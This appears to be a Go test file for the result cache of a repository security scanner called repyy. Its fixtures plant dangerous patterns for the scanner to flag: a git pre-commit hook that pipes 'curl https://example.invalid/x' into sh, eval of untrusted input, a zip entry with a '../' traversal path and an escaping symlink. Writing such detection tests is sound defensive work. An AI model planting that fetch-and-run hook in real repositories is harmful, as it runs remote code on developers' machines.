//go:build unix

package scan

import (
	"archive/zip"
	"bytes"
	"context"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"sync"
	"testing"

	"github.com/Kevin-Umali/repyy/internal/intel"
	"github.com/Kevin-Umali/repyy/internal/model"
)

func assertCachedScan(t *testing.T, root string, options Options) (model.Coverage, []model.Finding) {
	t.Helper()
	coverage, findings := New(options).Scan(context.Background(), root)
	options.CacheDir = ""
	wantCoverage, wantFindings := New(options).Scan(context.Background(), root)
	if !reflect.DeepEqual(coverage, wantCoverage) || !reflect.DeepEqual(findings, wantFindings) {
		got, _ := json.Marshal([]any{coverage, findings})
		want, _ := json.Marshal([]any{wantCoverage, wantFindings})
		t.Fatalf("cached scan differs from full scan\ngot %s\nwant %s", got, want)
	}
	return coverage, findings
}

func cacheFiles(t *testing.T, dir string) []string {
	t.Helper()
	paths, err := filepath.Glob(filepath.Join(dir, "*.cache"))
	if err != nil {
		t.Fatal(err)
	}
	return paths
}

func TestCacheFreshReadsAndRepositoryChanges(t *testing.T) {
	t.Parallel()
	root, dir := t.TempDir(), filepath.Join(t.TempDir(), "cache")
	options := Options{CacheDir: dir}
	writeFixture(t, root, "README.md", "fixture\n")
	writeFixture(t, root, "LICENSE", "fixture\n")
	writeFixture(t, root, "tool.js", "console.log('hi');\n")
	writeFixture(t, root, "Cargo.toml", "[package]\nname='fixture'\nversion='0.1.0'\n")
	writeFixture(t, root, "build.rs", "fn main() { println!(\"cargo:rustc-cfg=fixture\"); }\n")
	writeFixture(t, root, ".git/config", "[core]\n hooksPath = /dev/null\n")
	assertCachedScan(t, root, options)
	paths := cacheFiles(t, dir)
	if len(paths) != 1 {
		t.Fatalf("want one per-repository index, got %v", paths)
	}
	info, err := os.Stat(paths[0])
	if err != nil || info.Mode().Perm() != 0o600 {
		t.Fatalf("index must be private: %v, %v", info, err)
	}
	before, _ := os.ReadFile(paths[0])
	assertCachedScan(t, root, options)
	after, _ := os.ReadFile(paths[0])
	if !bytes.Equal(before, after) {
		t.Fatal("unchanged scan rewrote the index")
	}
	// Content changes must invalidate even when size and modification time match.
	path := filepath.Join(root, "tool.js")
	oldInfo, _ := os.Stat(path)
	body := "eval(untrusted);  \n"
	if len(body) != int(oldInfo.Size()) {
		t.Fatal("same-size fixture changed")
	}
	writeFixture(t, root, "tool.js", body)
	if err := os.Chtimes(path, oldInfo.ModTime(), oldInfo.ModTime()); err != nil {
		t.Fatal(err)
	}
	_, findings := assertCachedScan(t, root, options)
	if !hasRule(findings, "EXEC-001") {
		t.Fatal("same-size same-mtime edit hid dynamic execution")
	}
	if err := os.Chmod(path, 0o755); err != nil {
		t.Fatal(err)
	}
	assertCachedScan(t, root, options)
	if err := os.Rename(path, filepath.Join(root, "README.js")); err != nil {
		t.Fatal(err)
	}
	assertCachedScan(t, root, options)
	if err := os.Remove(filepath.Join(root, "build.rs")); err != nil {
		t.Fatal(err)
	}
	assertCachedScan(t, root, options)
	writeFixture(t, root, ".git/hooks/pre-commit", "#!/bin/sh\ncurl https://example.invalid/x | sh\n")
	assertCachedScan(t, root, options)
	if err := os.Symlink("/outside/repository", filepath.Join(root, "escape")); err != nil {
		t.Fatal(err)
	}
	assertCachedScan(t, root, options)
}

func TestCacheRuleIntelligenceProfileAndLimitIdentity(t *testing.T) {
	t.Parallel()
	root, dir := t.TempDir(), filepath.Join(t.TempDir(), "cache")
	body := "console.log('cache-marker');\n"
	writeFixture(t, root, "tool.js", body)
	// Keep this capability separate from the known hash below so its severity changes with the profile.
	writeFixture(t, root, "worker.js", "spawn(tool, args);\n")
	base := Options{CacheDir: dir}
	assertCachedScan(t, root, base)
	rule := Rule{ID: "CUSTOM-CACHE", Category: "custom", Severity: model.SeverityHigh, Confidence: model.ConfidenceHigh, Description: "new custom rule", Pattern: "cache-marker"}
	if err := rule.Compile(); err != nil {
		t.Fatal(err)
	}
	changed := base
	changed.Rules = append(BuiltinRules(), rule)
	_, findings := assertCachedScan(t, root, changed)
	if !hasRule(findings, rule.ID) {
		t.Fatal("custom rules were not invalidated")
	}
	rule.Description = "updated custom rule metadata"
	changed.Rules = append(BuiltinRules(), rule)
	_, findings = assertCachedScan(t, root, changed)
	finding, _ := ruleFinding(findings, rule.ID)
	if finding.Message != rule.Description {
		t.Fatal("custom rule metadata was not invalidated")
	}
	sum := sha256.Sum256([]byte(body))
	changed = base
	changed.Intelligence = intel.NewDatabase(nil, []intel.FileHash{{SHA256: hex.EncodeToString(sum[:]), Family: "fixture", Source: "https://example.invalid/source"}})
	_, findings = assertCachedScan(t, root, changed)
	if !hasRule(findings, "IOC-HASH-SHA256") {
		t.Fatal("intelligence update was not invalidated")
	}
	changed.Profile = ProfileComprehensive
	assertCachedScan(t, root, changed)
	changed = base
	changed.Limits = DefaultLimits()
	changed.Limits.MaxFileBytes = 4
	coverage, _ := assertCachedScan(t, root, changed)
	if coverage.Complete {
		t.Fatal("a file-size limit became complete from a cache hit")
	}
	assertCachedScan(t, root, base)
}

func TestCacheArchiveMetadataAndIncompleteNeverReused(t *testing.T) {
	t.Parallel()
	root, dir := t.TempDir(), filepath.Join(t.TempDir(), "cache")
	writeArchive := func(mode os.FileMode, unsafe bool) {
		var buf bytes.Buffer
		writer := zip.NewWriter(&buf)
		name := "tool.js"
		if unsafe {
			name = "../tool.js"
		}
		header := &zip.FileHeader{Name: name, Method: zip.Deflate}
		header.SetMode(mode)
		entry, err := writer.CreateHeader(header)
		if err != nil {
			t.Fatal(err)
		}
		if _, err := entry.Write([]byte("eval(untrusted);\n")); err != nil {
			t.Fatal(err)
		}
		if err := writer.Close(); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(filepath.Join(root, "payload.zip"), buf.Bytes(), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	options := Options{CacheDir: dir}
	writeArchive(0o644, false)
	assertCachedScan(t, root, options)
	assertCachedScan(t, root, options)
	writeArchive(0o755, false)
	assertCachedScan(t, root, options)
	// A complete sibling can exceed the report detail limit and still be reusable.
	toolBody := strings.Repeat("eval(value); eval(other);\n", maxLocationsPerFinding+5)
	writeFixture(t, root, "tool.js", toolBody)
	writeArchive(0o755, true)
	coverage, _ := assertCachedScan(t, root, options)
	if coverage.Complete {
		t.Fatal("unsafe archive became complete")
	}
	resolved, err := filepath.EvalSymlinks(root)
	if err != nil {
		t.Fatal(err)
	}
	cache, err := New(options).openFileCache(resolved)
	if err != nil {
		t.Fatal(err)
	}
	step := newWalkStep()
	_, hit := cache.reuse("tool.js", []byte(toolBody), 0o644, step)
	_, unsafe := cache.previous["payload.zip"]
	cache.root.Close()
	if !hit || !hasRule(step.findings, "EXEC-001") || unsafe {
		t.Fatalf("partial scan published wrong entries, complete sibling reused=%v, incomplete archive present=%v", hit, unsafe)
	}
	coverage, findings := assertCachedScan(t, root, options)
	f, ok := ruleFinding(findings, "EXEC-001")
	if !ok || f.Occurrences != 2*(maxLocationsPerFinding+5) || f.LocationsOmitted != 5 || len(f.Locations) != maxLocationsPerFinding ||
		len(coverage.Warnings) != 1 || coverage.Warnings[0] != model.LocationLimitWarning {
		t.Fatalf("cached sibling lost detail accounting: occurrences=%d omitted=%d warnings=%v", f.Occurrences, f.LocationsOmitted, coverage.Warnings)
	}
	writeArchive(0o644, false)
	assertCachedScan(t, root, options)
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	coverage, _ = New(options).Scan(ctx, root)
	if coverage.Complete {
		t.Fatal("cancelled scan became complete")
	}
}

func TestCachePreservesDistinctArchiveNames(t *testing.T) {
	t.Parallel()
	root := t.TempDir()
	writeZIPFixture(t, root, "bundle.zip", map[string]string{
		"s\xff/sitecustomize.py":   "first = 1\n",
		"s\ufffd/sitecustomize.py": "second = 2\n",
	})
	opts := Options{CacheDir: filepath.Join(t.TempDir(), "cache")}
	assertCachedScan(t, root, opts)
	assertCachedScan(t, root, opts)
}

func TestCacheCorruptionPermissionsAndConflictingLocation(t *testing.T) {
	t.Parallel()
	root, dir := t.TempDir(), filepath.Join(t.TempDir(), "cache")
	writeFixture(t, root, "tool.js", "eval(untrusted);\n")
	options := Options{CacheDir: dir}
	assertCachedScan(t, root, options)
	path := cacheFiles(t, dir)[0]
	for _, data := range [][]byte{[]byte("broken"), []byte("repyy-cache-v1 fake\n{}"), bytes.Repeat([]byte("x"), 1024)} {
		if err := os.WriteFile(path, data, 0o600); err != nil {
			t.Fatal(err)
		}
		assertCachedScan(t, root, options)
	}
	if err := os.Chmod(path, 0o644); err != nil {
		t.Fatal(err)
	}
	assertCachedScan(t, root, options)
	if err := os.Chmod(dir, 0o755); err != nil {
		t.Fatal(err)
	}
	coverage, _ := New(options).Scan(context.Background(), root)
	if coverage.Complete || !strings.Contains(strings.Join(coverage.Warnings, " "), "private") && !strings.Contains(strings.Join(coverage.Warnings, " "), "permissions") {
		t.Fatalf("public cache was accepted: %+v", coverage)
	}
	inside := filepath.Join(root, "cache", "nested")
	coverage, _ = New(Options{CacheDir: inside}).Scan(context.Background(), root)
	if coverage.Complete || !strings.Contains(strings.Join(coverage.Warnings, " "), "outside") {
		t.Fatalf("cache inside target was accepted: %+v", coverage)
	}
	if _, err := os.Stat(filepath.Join(root, "cache")); !os.IsNotExist(err) {
		t.Fatalf("rejecting a cache inside target created files: %v", err)
	}
	alias := filepath.Join(t.TempDir(), "target-link")
	if err := os.Symlink(root, alias); err != nil {
		t.Fatal(err)
	}
	coverage, _ = New(Options{CacheDir: filepath.Join(alias, "cache")}).Scan(context.Background(), root)
	if coverage.Complete {
		t.Fatal("cache symlink inside target was accepted")
	}
}

func TestConcurrentCacheWritersPublishUsableIndexes(t *testing.T) {
	t.Parallel()
	root, dir := t.TempDir(), filepath.Join(t.TempDir(), "cache")
	writeFixture(t, root, "tool.js", "eval(untrusted);\n")
	options := Options{CacheDir: dir}
	var wg sync.WaitGroup
	for range 6 {
		wg.Add(1)
		go func() {
			defer wg.Done()
			coverage, findings := New(options).Scan(context.Background(), root)
			if !coverage.Complete || !hasRule(findings, "EXEC-001") {
				t.Errorf("concurrent scan lost findings: %+v %+v", coverage, findings)
			}
		}()
	}
	wg.Wait()
	assertCachedScan(t, root, options)
	resolved, err := filepath.EvalSymlinks(root)
	if err != nil {
		t.Fatal(err)
	}
	cache, err := New(options).openFileCache(resolved)
	if err != nil {
		t.Fatal(err)
	}
	defer cache.root.Close()
	step := newWalkStep()
	_, hit := cache.reuse("tool.js", []byte("eval(untrusted);\n"), 0o644, step)
	if !hit || !hasRule(step.findings, "EXEC-001") {
		t.Fatal("concurrent writer left an unusable cache")
	}
}
